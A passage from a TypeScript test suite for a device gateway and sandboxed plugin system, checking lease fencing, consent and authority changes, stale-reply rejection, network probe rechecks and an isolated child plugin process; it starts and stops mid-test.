  expect(await x.cache.hget(x.keys.state(id), "phase")).toBe("answered");
  expect(await x.cache.zcard(x.keys.pending)).toBe(0);
  expect(requests(x.socket)).toHaveLength(1);
  await unchanged(x);
  c.dispose();
});

function work(m: Enrollment) {
  return scoped(() =>
    b.app
      .get(DialInRelay)
      .request(m.who.deviceId, { op: "stat", args: { path: "/w/file" } }, { timeoutMs: 10000 }),
  );
}

function grantWorker() {
  const app = b.app;
  return new GrantWorker(
    app.get(KernelDb),
    app.get(TransactionHost),
    app.get(OutboxService),
    app.get(PermissionCeilingWrites),
    app.get(DeviceProviders),
    app.get(HostPlacements),
  );
}

async function oweTree(m: Enrollment, reason = "withdrawn") {
  const { deviceId, accountId } = m.who;
  const agent = randomUUID(),
    conversationId = randomUUID(),
    placementId = randomUUID(),
    treeId = randomUUID();
  const service = "local-agents.agents",
    epoch = m.consent.epoch;
  const key = {
    ...m.who,
    instanceId: deviceId,
    conversationId,
    service,
    placementId,
    treeId,
    agent: "codex",
    mode: "full-access",
    root: "/w",
    extension: "local-agents",
    initiator: "person" as const,
  };
  const outbox = b.app.get(OutboxService);
  const { bindingId } = await scoped(() =>
    b.app.get(TransactionHost).run(async () => {
      const tx = b.app.get(KernelDb).db;
      await tx
        .selectFrom("orgs")
        .select("id")
        .where("id", "=", orgId)
        .forNoKeyUpdate()
        .executeTakeFirstOrThrow();
      await tx
        .selectFrom("devices")
        .select("id")
        .where("org_id", "=", orgId)
        .where("id", "=", deviceId)
        .forNoKeyUpdate()
        .executeTakeFirstOrThrow();
      await b.app.get(PermissionCeilingWrites).lock(m.who, "device");
      await sql`insert into capybara.agents(id,org_id,visibility,owner_account_id,current_version) values(${agent},${orgId},'org',${accountId},1)`.execute(
        tx,
      );
      await sql`insert into capybara.conversations(id,org_id,account_id,agent_id,device_id,kind) values(${conversationId},${orgId},${accountId},${agent},${deviceId},'chat')`.execute(
        tx,
      );
      await sql`insert into capybara.device_service_placements(org_id,device_id,account_id,extension,service,placement_id,generation,status,spec,digest,machine_id,epoch)
 values(${orgId},${deviceId},${accountId},'local-agents','agents',${placementId},1,'ready','{}','digest',${m.machineId},${epoch})`.execute(
        tx,
      );
      await sql`insert into capybara.device_owner_consents(id,org_id,device_id,account_id,machine_id,epoch,kind,service,files_digest,decision)
 values(${randomUUID()},${orgId},${deviceId},${accountId},${m.machineId},${epoch},'hostServices',null,null,'{}'),
 (${randomUUID()},${orgId},${deviceId},${accountId},${m.machineId},${epoch},'service',${service},'digest','{}')`.execute(
        tx,
      );
      const reserved = await reserveTree(tx, outbox, key);
      expect(await confirmTree(tx, key, 1)).toBe(true);
      await stopTreeBinding(tx, outbox, key, reason);
      return reserved;
    }),
  );
  await flush();
  const read = async (connectionId?: string) => {
    const slot = connectionId
      ? `connected-${sha256Hex(JSON.stringify([orgId, deviceId, m.machineId, connectionId]))}`
      : "stop";
    const job_id = `device-grant-${slot}-${bindingId}-1`;
    const row = await db
      .selectFrom("outbox")
      .selectAll()
      .where("org_id", "=", orgId)
      .where("job_id", "=", job_id)
      .executeTakeFirstOrThrow();
    expect(row).toMatchObject({
      job_name: "device-grant",
      attempts: 1,
      data: { kind: "stop", orgId, deviceId, id: bindingId, revision: 1 },
    });
    expect(await jobs(b).getJob(job_id)).toBeUndefined();
    return row;
  };
  async function check(settled = false) {
    expect((await machine(m)).pending_ceiling_reductions).toEqual([]);
    const binding = await db
      .selectFrom("device_work_bindings")
      .selectAll()
      .where("org_id", "=", orgId)
      .where("id", "=", bindingId)
      .executeTakeFirstOrThrow();
    expect(binding).toMatchObject({
      machine_id: m.machineId,
      epoch,
      placement_id: placementId,
      tree_id: treeId,
      instance_id: deviceId,
      status: settled ? "stopped" : "stopping",
    });
    const debt = await db
      .selectFrom("device_provider_stop_evidence")
      .selectAll()
      .where("org_id", "=", orgId)
      .where("source_id", "=", bindingId)
      .executeTakeFirstOrThrow();
    expect(debt.settled_at).toEqual(settled ? expect.any(Date) : null);
  }
  return { read, check, target: { service, placementId, treeId } };
}

it.each(["wrong", "missing", "exact"])(
  "keeps the tree drain gate until the ordinary receipt is exact (%s)",
  async (proof) => {
    retention = true;
    const holder = (await install(a)).holder;
    const m = await enroll();
    const first = await connect(a, m);
    const tree = await oweTree(m);
    const original = await tree.read();
    await tree.check();
    await closeSocket(first);
    const socket = await connect(a, m);
    const id = socket.ready.connectionId;
    const connected = await tree.read(id);
    expect(holder.draining(id)).toBe(true);
    await expect(work(m)).rejects.toThrow();
    expect(requests(socket)).toEqual([]);
    const worker = grantWorker();
    const done = scoped(() => worker.process(original.data as GrantJob)).then(
      () => true,
      () => false,
    );
    const req = await waitFor(async () => requests(socket)[0]);
    expect(req.body).toEqual({ op: "stopTree", args: tree.target });
    reply(
      socket,
      req.id,
      proof === "exact"
        ? tree.target
        : proof === "wrong"
          ? { ...tree.target, treeId: randomUUID() }
          : {},
    );
    expect(await done).toBe(proof === "exact");
    await tree.check(proof === "exact");
    expect(await tree.read()).toEqual(original);
    expect(await tree.read(id)).toEqual(connected);
    expect(holder.draining(id)).toBe(true);
    if (proof === "exact") {
      const sent = work(m);
      const stat = await waitFor(async () => requests(socket)[1]);
      expect(stat.body).toMatchObject({ op: "stat" });
      const answer = { ok: true, result: null };
      reply(socket, stat.id, answer);
      expect(await sent).toEqual(answer);
      expect(holder.draining(id)).toBe(false);
    } else await expect(work(m)).rejects.toThrow();
    await noConsumers();
  },
);

// The ledger persists activity and authority alongside the fields the machine receives.
function networkGrant(m: Enrollment) {
  const now = Date.now();
  return buildReplacement(
    { machineId: m.machineId, epoch: m.consent.epoch, provenance: "test" },
    [
      {
        conversationId: randomUUID(),
        decisions: [{ id: randomUUID(), host: "private.test:443" }],
        loopbackPorts: [{ port: 8080, expiresAt: now + 120_000 }],
      },
    ],
    now,
  );
}

async function networkSetup(pending = false) {
  retention = true;
  const holder = (await install(a)).holder;
  const caller = (await install(b)).caller;
  const m = await enroll(),
    deviceId = m.who.deviceId;
  const socket = await connect(a, m);
  if (pending) await lower(m, { outsideSandbox: false });
  const { snapshot, scopes } = networkGrant(m);
  const { service, expiresAt } = snapshot;
  await db
    .insertInto("device_service_networks")
    .values({
      org_id: orgId,
      device_id: deviceId,
      account_id: m.who.accountId,
      machine_id: m.machineId,
      epoch: m.consent.epoch,
      service,
      revision: 1,
      generation: randomUUID(),
      pending: true,
      expires_at: new Date(expiresAt),
      provenance: "test",
      scopes: JSON.stringify(scopes),
    })
    .execute();
  const capture = () => scoped(() => caller.capture(deviceId, { networkService: service }, 10000));
  const ping = gate();
  let p: Buffer | undefined;
  socket.ws.on("ping", (data) => {
    if (data.toString().startsWith("cp10:")) {
      p = data;
      ping.open();
    }
  });
  const c = await capture();
  const sent = scoped(() => c.network(c.signal)).catch((e: unknown) => e);
  if (pending) {
    expect(isDeviceRequestNotSent(await sent)).toBe(true);
    expect(p).toBeUndefined();
  } else await ping.promise;
  const keys = isolatedKeys(deviceId, socket.ready.connectionId),
    cache = a.app.get(DialInGateway).redis;
  return {
    m,
    c,
    sent,
    capture,
    holder,
    keys,
    cache,
    socket,
    body: { op: "service.network", ...snapshot },
    pong: () => socket.ws.pong(required(p)),
  };
}

it.each(["success", "authority", "lease"])(
  "rechecks a network probe after pong (%s)",
  async (kind) => {
    const x = await networkSetup();
    const id = x.c.gateway.requestId();
    expect(await x.cache.hget(x.keys.state(id), "phase")).toBe("claimed");
    if (kind === "authority") await advance(x.m);
    if (kind === "lease") await x.cache.del(deviceLeaseKey(x.m.who.deviceId));
    x.pong();
    if (kind === "success") {
      const req = await waitFor(async () => requests(x.socket)[0]);
      expect(req).toEqual({
        type: "req",
        id,
        deadlineMs: 10000,
        body: x.body,
        transportBoundMs: 5000,
      });
      const body = {
        ok: true,
        result: { service: x.body.service, revision: 1, epoch: x.body.epoch },
      };
      reply(x.socket, id, body);
      expect(await x.sent).toEqual({ type: "res", id, body });
    } else {
      expect(isDeviceRequestNotSent(await x.sent)).toBe(true);
      expect(requests(x.socket)).toEqual([]);
    }
    x.c.dispose();
  },
);

it("counts one pending probe and 31 queued attempts against one limit", async () => {
  const x = await networkSetup();
  const block = barrier(a, "take");
  const calls = await Promise.all(Array.from({ length: 31 }, () => x.capture()));
  const sending = calls.map((c) => scoped(() => c.network(c.signal)).catch((e: unknown) => e));
  await block.hit;
  await waitFor(async () => (await x.cache.zcard(x.keys.pending)) === 32);
  expect(await x.cache.llen(x.keys.list)).toBe(31);
  const overflow = await x.capture();
  const result = scoped(() => overflow.network(overflow.signal)).catch((e: unknown) => e);
  expect(isDeviceRequestNotSent(await result)).toBe(true);
  expect(await x.cache.exists(x.keys.state(overflow.gateway.requestId()))).toBe(0);
  for (const c of [...calls, x.c, overflow]) c.dispose();
  await Promise.all([...sending, x.sent]);
  block.release();
  expect(await x.cache.zcard(x.keys.pending)).toBe(0);
});

it.each(["take", "claim", "reserve", "reserved", "disposal"])(
  "keeps the write fenced through %s",
  async (stage) => {
    const x = await setup();
    const c = await x.capture();
    const key = x.keys.state(c.gateway.requestId());
    const block = barrier(
      a,
      stage === "reserved" ? "reserve" : stage === "disposal" ? "claim" : stage,
      stage === "claim" || stage === "reserved" || stage === "disposal",
    );
    const sent = transmit(c);
    await block.hit;
    await waitFor(async () => (await x.cache.exists(key)) === 1);
    if (stage === "reserved" || stage === "disposal") await x.holder.dispose();
    else if (stage === "reserve") await x.cache.del(deviceLeaseKey(x.deviceId));
    else await advance(x.m);
    block.release();
    if (stage === "reserved") c.dispose();
    const outcome = await sent;
    if (stage === "reserved") {
      expect(outcome).toSatisfy(isSandboxOperationOutcomeUnknownError);
      expect(await x.cache.hget(key, "phase")).toBe("may-have-sent");
    } else expect(isDeviceRequestNotSent(outcome)).toBe(true);
    expect(requests(x.socket)).toEqual([]);
    await unchanged(x);
    c.dispose();
  },
);

it("never redirects a claimed attempt across a connection change", async () => {
  const x = await setup(),
    c = await x.capture();
  const blocked = barrier(a, "claim", true);
  const sent = transmit(c);
  await blocked.hit;
  const next = await connect(b, x.m);
  const holder = required(await x.cache.get(deviceLeaseKey(x.deviceId)));
  const currentKey = deviceTransportKey(x.deviceId, holder);
  const publication = required(await x.cache.get(currentKey));
  const ttl = await x.cache.pttl(currentKey);
  expect(JSON.parse(publication)).toMatchObject({
    connectionId: next.ready.connectionId,
    machineId: x.m.machineId,
    programRunId: next.programRunId,
    maxFrameBytes: 65536,
    isolatedV1: true,
  });
  await x.holder.dispose();
  expect(await x.cache.get(currentKey)).toEqual(publication);
  const remaining = await x.cache.pttl(currentKey);
  expect(remaining).toBeGreaterThan(0);
  expect(remaining).toBeLessThanOrEqual(ttl);
  await expect(scoped(c.check)).rejects.toThrow();
  const fresh = await x.capture();
  expect(fresh.gateway.connectionId).toBe(next.ready.connectionId);
  await scoped(fresh.check);
  fresh.dispose();
  blocked.release();
  expect(isDeviceRequestNotSent(await sent)).toBe(true);
  const control = await controlBarrier(x, next);
  expect(requests(x.socket)).toEqual([]);
  expect(requests(next).map((frame) => frame.id)).toEqual([control]);
  await unchanged(x, next);
  c.dispose();
});
it.each(["abort", "same-run", "new-run", "generation"])(
  "does not accept a late reply after %s",
  async (kind) => {
    const x = await setup(),
      c = await x.capture();
    const sent = transmit(c);
    const req = await waitFor(async () => requests(x.socket)[0]);
    if (kind === "generation") await advance(x.m);
    const next =
      kind === "same-run" || kind === "new-run"
        ? await connect(b, x.m, kind === "same-run" ? x.socket.programRunId : randomUUID())
        : x.socket;
    if (kind === "abort") {
      c.dispose();
      expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
    }
    await completedReply(next, req.id, { ok: true, result: x.debt.pair.expected });
    await unanswered(x, req.id, next);
    // T15: only the authenticated holder's answer to an abandoned request frees its slot early;
    // otherwise the slot stays charged until its original deadline
    const charged = await x.cache.zscore(x.keys.pending, req.id);
    expect(charged === null).toBe(kind === "abort");
    expect(await x.cache.hget(x.keys.state(req.id), "ended")).toBe(kind === "abort" ? "1" : null);
    if (kind === "generation") {
      expect(c.signal.aborted).toBe(false);
      expect(await x.cache.hexists(x.keys.state(req.id), "closed")).toBe(1);
    }
    expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
    expect(requests(x.socket).map((frame) => frame.id)).toEqual([req.id]);
    if (next !== x.socket) expect(requests(next)).toEqual([]);
    await unchanged(x, next);
    c.dispose();
  },
);

it("rejects a substituted well-formed body before claiming the id", async () => {
  const x = await setup();
  const c = await x.capture();
  const block = barrier(a, "take");
  const sent = transmit(c);
  await block.hit;
  const head = await waitFor(() => x.cache.lindex(x.keys.list, 0));
  const changed = JSON.parse(head);
  delete changed.request.body.args.hostServices;
  await x.cache.lset(x.keys.list, 0, JSON.stringify(changed));
  block.release();
  await waitFor(async () => (await x.cache.llen(x.keys.list)) === 0);
  expect(block.observed("claim")).toBe(false);
  expect(await x.cache.hget(x.keys.state(c.gateway.requestId()), "phase")).toBe("queued");
  expect(requests(x.socket)).toEqual([]);
  c.dispose();
  expect(isDeviceRequestNotSent(await sent)).toBe(true);
});

it("ignores a reply before reservation even when dispatch permission has changed", async () => {
  const x = await setup();
  const c = await x.capture();
  const id = c.gateway.requestId();
  const block = barrier(a, "take");
  const sent = transmit(c);
  await waitFor(async () => (await x.cache.llen(x.keys.list)) === 1);
  await advance(x.m);
  await completedReply(x.socket, id, { ok: true, result: x.debt.pair.expected });
  expect(await x.cache.hmget(x.keys.state(id), "phase", "closed")).toEqual(["queued", null]);
  block.release();
  expect(await sent).toSatisfy(isDeviceRequestNotSent);
  expect(requests(x.socket)).toEqual([]);
  c.dispose();
});

it("rechecks the original admission atomically before closing a dropped reply", async () => {
  const x = await setup();
  const c = await x.capture();
  const poll = barrier(b, "result");
  const sent = transmit(c);
  const { id } = await waitFor(async () => requests(x.socket)[0]);
  await poll.hit;
  await advance(x.m);
  const close = barrier(a, "close");
  const handled = completedReply(x.socket, id, { ok: true, result: x.debt.pair.expected });
  await close.hit;
  await x.cache.hset(x.keys.state(id), "mac", "replaced");
  close.release();
  await handled;
  expect(await x.cache.hexists(x.keys.state(id), "closed")).toBe(0);
  await unanswered(x, id);
  poll.release();
  expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
  c.dispose();
});

it("refuses a duplicate reservation and an already taken ordinary id", async () => {
  const x = await setup();
  for (const type of ["state", "ordinary"]) {
    const c = await x.capture();
    const id = c.gateway.requestId();
    const key = type === "state" ? x.keys.state(id) : deviceTakenKey(id);
    await x.cache.set(key, "reserved", "PX", 10000);
    expect(isDeviceRequestNotSent(await transmit(c))).toBe(true);
    expect(await x.cache.get(key)).toBe("reserved");
    expect(await x.cache.llen(x.keys.list)).toBe(0);
    c.dispose();
  }
});

it("does not convert absolute expiry into an unsent result after reservation", async () => {
  const x = await setup();
  const c = await x.capture(2000);
  const sent = transmit(c, 2000);
  const req = await waitFor(async () => requests(x.socket)[0]);
  expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
  await completedReply(x.socket, req.id, { ok: true, result: x.debt.pair.expected });
  await unanswered(x, req.id);
  await unchanged(x);
  c.dispose();
});

it("refuses before probe when the credential query denies despite a valid host pair", async () => {
  const x = await networkSetup(true);
  expect(x.c.dispatchGeneration).toBe("[2,2]");
  expect(requests(x.socket)).toEqual([]);
  expect(await x.cache.hget(x.keys.state(x.c.gateway.requestId()), "phase")).toBe("refused");
  x.c.dispose();
});

// The regular apps have already booted. Only the independent fixture revision uses pipes.

const fixtureLogin = `t12_${randomUUID().replaceAll("-", "")}`;
const fixturePassword = randomUUID();
let provisioned = false;
/**
 * The real isolated child of the device-local fixture. `openGrant`: a call made by the kernel's
 * own entry (the SandboxService path through the installed seam) gets a test grant that stays
 * live while the child runs; the helpers below set their own.
 */
async function childRevision(
  opts: { openGrant?: boolean; caller?: TestKernel; hostStop?: boolean } = {},
) {
  const controller = new AbortController();
  const revision = randomUUID();
  const password = fixturePassword;
  const url = new URL(pg.url);
  url.username = fixtureLogin;
  url.password = password;
  if (!provisioned) {
    // Only the synthetic test schema, created empty by the ordinary bootstrap.
    await db.transaction().execute(async (tx) => {
      await sql.raw(`CREATE ROLE ${fixtureLogin} LOGIN PASSWORD '${password}'`).execute(tx);
      await sql`GRANT CONNECT ON DATABASE ${sql.id(url.pathname.slice(1))} TO ${sql.id(fixtureLogin)}`.execute(
        tx,
      );
      await sql`ALTER SCHEMA plugin_device_local OWNER TO ${sql.id(fixtureLogin)}`.execute(tx);
    });
    provisioned = true;
    const connection = new postgresDriver.Client({ connectionString: url.href });
    try {
      await connection.connect();
      await assertExtensionSession(connection, fixtureLogin, "plugin_device_local");
      await assertExtensionSchemaOwner(connection, "plugin_device_local", fixtureLogin);
    } finally {
      await connection.end();
    }
  }
  const root = await mkdtemp(join("/tmp", "t12-"));
  const source = await readFile(
    new URL("../fixtures/plugins/isolated-device-provider/index.ts", import.meta.url),
    "utf8",
  );
  // The shared fixture omits this optional broker method for the absence tests.
  const childSource = opts.hostStop
    ? source.replace("stopService: refused,", "stopService: refused, stopHostService: refused,")
    : source;
  await writeFile(join(root, "index.mjs"), stripTypeScriptTypes(childSource));
  const children = new Set<ReturnType<typeof spawn>>();
  vi.spyOn(sandboxLauncher, "startExtensionSandbox").mockImplementation(async () => {
    const worker = spawn(
      process.execPath,
      [
        "--conditions=@capybara-hq/source",
        "--import",
        import.meta.resolve("tsx"),
        fileURLToPath(new URL("../helpers/policy-child.ts", import.meta.url)),
      ],
      {
        cwd: root,
        stdio: ["pipe", "pipe", "pipe", "ipc"],
        env: {
          TSX_TSCONFIG_PATH: fileURLToPath(
            new URL("../../../../tsconfig.base.json", import.meta.url),
          ),
        },
      },
    );
    if (!worker.stdin || !worker.stdout || !worker.stderr) throw Error("Missing pipes");
    children.add(worker);
    const exited = once(worker, "exit").then(() => {
      children.delete(worker);
    });
    await Promise.race([
      once(worker, "message"),
      exited.then(() => {
        throw Error("Child exited before setup");
      }),
    ]);
    return {
      input: worker.stdin,
      output: worker.stdout,
      stderr: worker.stderr,
      exited,
      close: async () => {
        worker.kill();
        await exited;
      },
    };
  });
  let invocation: BoundDeviceCall | undefined;
  const options: Parameters<typeof isolatedRevision>[0] = {
    manifest: fixture,
    section: { entry: "./index.mjs", manifest: staticManifestOf(fixture) },
    revision,
    allowInsecureLoopback: true,
    identity: {
      login: url.username,
      url: url.href,
    },
    backend: testEngineBackend({ image: "sandbox", socketDir: root }),
    // a mocked sandbox stages nothing
    package: { root: root, files: new Map() },
    runtimeUrl: pg.url,
    session: "test-host",
    socketDir: root,
    signal: controller.signal,
    codecSinkBudget: new CodecSinkBudget(),
    quota: new IsolatedExtensionQuota(),
    cleanupFault() {},
    rls: "enforce",
    databaseTimeouts: { statementMs: 60000, idleInTransactionMs: 30000 },
    roles: opts.caller?.app.get(KernelConfigService).get().roles ?? ["worker", "gateway"],
    effective: async () => ({ ok: true, config: { token: "isolated-only-sentinel" } }),
    authorize: async (requested) => {
      const active = invocation;
      if (!active && opts.openGrant && requested === orgId)
        return {
          signal: controller.signal,
          authoritySignal: controller.signal,
          release() {},
          confirm: async () => !controller.signal.aborted,
        };
      if (!active || requested !== active.orgId) throw Error("No live test grant");
      await active.check();
      return {
        signal: active.signal,
        authoritySignal: active.signal,
        release() {},
        confirm: async () => {
          await active.check();
          return active === invocation;
        },
      };
    },
    broker: {
      plugin: fixture.name,
      current: () => !controller.signal.aborted,
      network: async () => false,
      effects: () => {
        throw Error("unexpected effect");
      },
      keys: () => {
        throw Error("unexpected key");
      },
    },
  };
  let adapter: Awaited<ReturnType<typeof isolatedRevision>> | undefined;
  let provider: DeviceProvider | undefined;
  const ctx = {
    signal: controller.signal,
    draining: controller.signal,
    log: createLogger("error"),
    ledger: { add() {} },
    provide(point: string, p: DeviceProvider) {
      expect(point).toBe("device-provider@2");
      provider = p;
    },
  } as unknown as KernelExtensionContext;
  const close = async () => {
    controller.abort();
    await adapter?.dispose?.(ctx);
    for (const child of children) child.kill();
    await rm(root, { recursive: true, force: true });
  };
  try {
    adapter = await isolatedRevision(options);
    await adapter.setup(ctx);
    if (!provider) throw Error("Missing child registration");
    const point = provider;
    const invoke = async (c: Captured, method: "report" | "lowerCeiling") =>
      scoped(async () => {
        const leases = (opts.caller ?? b).app.get(SandboxLeases);
        const g = c.gateway;
        const held = await leases.acquireShared(g.deviceId, 1, c.signal, 2000);
        const lifetime = linkSignals([c.signal, controller.signal, held.signal]);
        const binding: BoundDeviceCall = {
          method,
          revision,
          orgId: g.orgId,
          deviceId: g.deviceId,
          instanceId: g.instanceId,
          provider: fixture.name,
          point: "device-provider@2",
          generation: g.generation,
          connection: {
            machineId: g.machineId,
            leaseGeneration: g.leaseGeneration,
            connectionId: g.connectionId,
          },
          holder: held.token,
          parentDeadline: c.deadline,
          signal: lifetime.signal,
          principal: { kind: "worker" },
          check: async () => {
            lifetime.signal.throwIfAborted();
            await c.check();
            if (!(await leases.holderLive(g.deviceId, held.token))) throw Error("Holder lost");
            lifetime.signal.throwIfAborted();
          },
          dispose: () => {
            lifetime.abort();
            c.dispose();
          },
        };
        try {
          if (!c.lower || !c.ceiling) throw Error("No reduction");
          invocation = binding;
          return await invokeDeviceFixture(
            point,
            binding,
            { orgId, deviceId: g.deviceId, handle: null },
            method === "report"
              ? undefined
              : { lower: c.lower, io: { gateway: g, ceiling: c.ceiling, timeoutMs: 10000 } },
          );
        } finally {
          invocation = undefined;
          await held.release();
          expect(c.signal.aborted).toBe(true);
        }
      });
    // Any broker work method through the same bound host entry, for a "work" capture.
    const work = async (
      c: Captured,
      call: DeviceWorkCall,
      // The device owner unless a case runs as a worker (stops only).
      principal: BoundDeviceCall["principal"] = {
        kind: "account",
        accountId: c.gateway.accountId,
        conversationId: null,
      },
      timeoutMs = 10000,
    ) =>
      scoped(async () => {
        const leases = (opts.caller ?? b).app.get(SandboxLeases);
        const g = c.gateway;
        const held = await leases.acquireShared(g.deviceId, 1, c.signal, 2000);
        const lifetime = linkSignals([c.signal, controller.signal, held.signal]);
        const binding: BoundDeviceCall = {
          method: call.method,
          revision,
          orgId: g.orgId,
          deviceId: g.deviceId,
          instanceId: g.instanceId,
          provider: fixture.name,
          point: "device-provider@2",
          generation: g.generation,
          connection: {
            machineId: g.machineId,
            leaseGeneration: g.leaseGeneration,
            connectionId: g.connectionId,
          },
          holder: held.token,
          parentDeadline: c.deadline,
          signal: lifetime.signal,
          principal,
          check: async () => {
            lifetime.signal.throwIfAborted();
            await c.check();
            if (!(await leases.holderLive(g.deviceId, held.token))) throw Error("Holder lost");
            lifetime.signal.throwIfAborted();
          },
          dispose: () => {
            lifetime.abort();
            c.dispose();
          },
        };
        try {
          invocation = binding;
          return await invokeIsolatedDevice(point, binding, call, { gateway: g, timeoutMs });
        } finally {
          invocation = undefined;
          await held.release();
        }
      });
    // An isolated stream: the binding, its lease and the test grant stay live until it closes.
    const stream = async (c: Captured, open: NonNullable<LocalGateway["openStream"]>) =>
      scoped(async () => {
        const leases = (opts.caller ?? b).app.get(SandboxLeases);
        const g = c.gateway;
        const held = await leases.acquireShared(g.deviceId, 1, c.signal, 2000);
        const lifetime = linkSignals([c.signal, controller.signal, held.signal]);
        const binding: BoundDeviceCall = {
          method: "openStream",
          revision,
          orgId: g.orgId,
          deviceId: g.deviceId,
          instanceId: g.instanceId,
          provider: fixture.name,
          point: "device-provider@2",
          generation: g.generation,
          connection: {
            machineId: g.machineId,
            leaseGeneration: g.leaseGeneration,
            connectionId: g.connectionId,
          },
          holder: held.token,
          parentDeadline: c.deadline,
          signal: lifetime.signal,
          // A stream acts for the device owner.
          principal: { kind: "account", accountId: g.accountId, conversationId: null },
          check: async () => {
            lifetime.signal.throwIfAborted();
            await c.check();
            if (!(await leases.holderLive(g.deviceId, held.token))) throw Error("Holder lost");
            lifetime.signal.throwIfAborted();
          },
          dispose: () => {
            lifetime.abort();
            c.dispose();
          },
        };
        invocation = binding;
        const end = async () => {
          if (invocation === binding) invocation = undefined;
          await held.release();
        };
        try {
          const opened = (await invokeIsolatedDevice(
            point,
            binding,
            {
              method: "openStream",
              args: { h: { id: g.deviceId }, target: { service: "demo.echo" } },
            },
            { gateway: { ...g, openStream: open }, timeoutMs: 10000 },
          )) as DeviceStream;
          const released = opened.closed.then(end);
          return {
            stream: opened,
            released,
            lifetime: lifetime.signal,
            revoke: () => {
              if (invocation === binding) invocation = undefined;
            },
            loseLease: () => held.release(),
          };
        } catch (error) {
          await end();
          throw error;
        }
      });
    return { close, invoke, work, stream, point, children, quota: options.quota };
  } catch (e) {
    await close();
    throw e;
  }
}

it.each(["original", "reconnect", "epoch", "revision", "outsideSandbox", "hostServices"] as const)(
  "relays the real child reduction without clearing the head (%s)",
  async (mode) => {
    const x = await setup();
    const child = await childRevision();
    try {
      const report = await child.invoke(await x.capture(), "report");
      if (!report || !("description" in report)) throw Error("Report missing");
      const pid = Number(report.revision);
      expect(pid).not.toBe(process.pid);
      expect([...child.children].some((p) => p.pid === pid)).toBe(true);
      console.info("Ordinary plugin kernels, separate private-pipe child", {
        host: process.pid,
        child: pid,
      });
      expect(await x.cache.exists(x.keys.list, x.keys.pending)).toBe(0);
      if (mode === "reconnect") await closeSocket(x.socket);
      const socket = mode === "reconnect" ? await connect(a, x.m) : x.socket;
      const id = socket.ready.connectionId;
      expect(x.holder.draining(id)).toBe(mode === "reconnect");
      await expect(work(x.m)).rejects.toThrow();
      const c = await x.capture();
      const issued = vi.spyOn(CodecInvocation.prototype, "issueHandle");
      const released = vi.spyOn(CodecInvocation.prototype, "releaseHandle");
      const sent = child.invoke(c, "lowerCeiling").then(
        (value) => ({ ok: true as const, value }),
        (error) => ({ ok: false as const, error }),
      );
      const req = await Promise.race([
        waitFor(async () => requests(socket)[0]),
        sent.then(() => {
          throw Error("No frame");
        }),
      ]);
      const state = isolatedKeys(x.deviceId, id).state(c.gateway.requestId());
      const bytes = await x.cache.hget(state, "raw");
      if (!bytes) throw Error("Missing original");
      expect(
        bytes.includes("isolated-only-sentinel") ||
          bytes.includes(fixturePassword) ||
          bytes.includes(x.m.credential),
      ).toBe(false);
      const original = JSON.parse(bytes);
      expect(original.request.deadlineMs).toBeGreaterThan(0);
      expect(original.request.deadlineMs).toBeLessThan(10000);
      expect(original.expiresAt).toBe(c.gateway.queuedAt + original.request.deadlineMs);
      expect(req).toStrictEqual({
        type: "req",
        id: c.gateway.requestId(),
        deadlineMs: original.request.deadlineMs,
        body: { op: "lowerCeiling", args: x.debt.pair.lower },
      });
      // The broker spends its T10 ticket before the local transport issues the
      // one-shot gateway grant. Observe both on this invocation before any reply.
      const codec = issued.mock.contexts[0];
      if (!(codec instanceof CodecInvocation)) throw Error("Missing codec invocation");
      const ticket = issued.mock.calls[0]?.[0] as { bound?: BoundDeviceCall };
      expect(ticket.bound?.deviceId).toBe(x.deviceId);
      expect(ticket.bound?.orgId).toBe(orgId);
      expect(ticket.bound?.method).toBe("lowerCeiling");
      const spent = () => {
        // A successful body can also issue a pull handle. Only one broker ticket
        // is allowed and every handle must have its own successful release.
        expect(
          issued.mock.calls.filter(
            ([value]) => value && typeof value === "object" && "bound" in value,
          ),
        ).toHaveLength(1);
        expect(released).toHaveBeenCalledTimes(issued.mock.calls.length);
        for (const [i, handle] of issued.mock.results.entries()) {
          if (handle.type !== "return") throw Error("Missing handle");
          expect(issued.mock.contexts[i] === codec && released.mock.contexts[i] === codec).toBe(
            true,
          );
          expect(released.mock.calls[i]?.[0] === handle.value).toBe(true);
          expect(released.mock.results[i]).toEqual({ type: "return", value: true });
        }
        expect(codec.referenceCount).toBe(0);
      };
      expect(issued).toHaveBeenCalledTimes(2);
      spent();
      const expected = x.debt.pair.expected;
      const exact = mode === "original" || mode === "reconnect";
      const receipt = parseMachineConsent(
        exact
          ? expected
          : {
              ...expected,
              [mode]:
                mode === "epoch"
                  ? randomUUID()
                  : mode === "revision"
                    ? expected.revision + 1
                    : true,
            },
      );
      if (!exact) expect(() => parseLowerCeilingAck(receipt, expected)).toThrow();
      const body = { ok: true, result: receipt };
      await completedReply(socket, req.id, body);
      const outcome = await sent;
      const keys = isolatedKeys(x.deviceId, id);
      expect(await x.cache.hget(state, "phase")).toBe("answered");
      expect(JSON.parse(required(await x.cache.get(keys.result(req.id))))).toStrictEqual({
        type: "res",
        id: req.id,
        body,
      });
      expect(await x.cache.exists(deviceResKey(req.id), deviceTakenKey(req.id), keys.list)).toBe(0);
      expect(outcome.ok).toBe(exact);
      if (outcome.ok) expect(parseLowerCeilingAck(outcome.value, expected)).toEqual(expected);
      else expect(outcome.error).toBeInstanceOf(Error);
      spent();
      expect(await x.cache.zcard(isolatedKeys(x.deviceId, id).pending)).toBe(0);
      expect(x.holder.draining(id)).toBe(mode === "reconnect");
      await expect(work(x.m)).rejects.toThrow();
      expect(requests(socket)).toHaveLength(1);
      await unchanged(x, socket);
    } finally {
      await child.close();
    }
  },
);

it.each(["consent", "authority"])(
  "rejects the stale real child at TAKE after a same-socket %s change",
  async (kind) => {
    const x = await setup({ outsideSandbox: false });
    const child = await childRevision();
    try {
      const c = await x.capture(),
        id = c.gateway.requestId();
      const lease = await x.cache.get(deviceLeaseKey(x.deviceId));
      const block = barrier(a, "take");
      const result = child.invoke(c, "lowerCeiling").then(
        () => false,
        () => true,
      );
      await Promise.race([
        block.hit,
        result.then(() => {
          throw Error("Did not reach gateway");
        }),
      ]);
      // A ping can reach TAKE before the child has enqueued its frame.
      const head = JSON.parse(await waitFor(() => x.cache.lindex(x.keys.list, 0)));
      expect(head.id).toBe(id);
      expect(head.pin.dispatchGeneration).toBe("[2,2]");
      expect(head.request.body).toEqual({ op: "lowerCeiling", args: x.debt.pair.lower });
      const tail = kind === "consent" ? await lower(x.m, { hostServices: false }) : undefined;
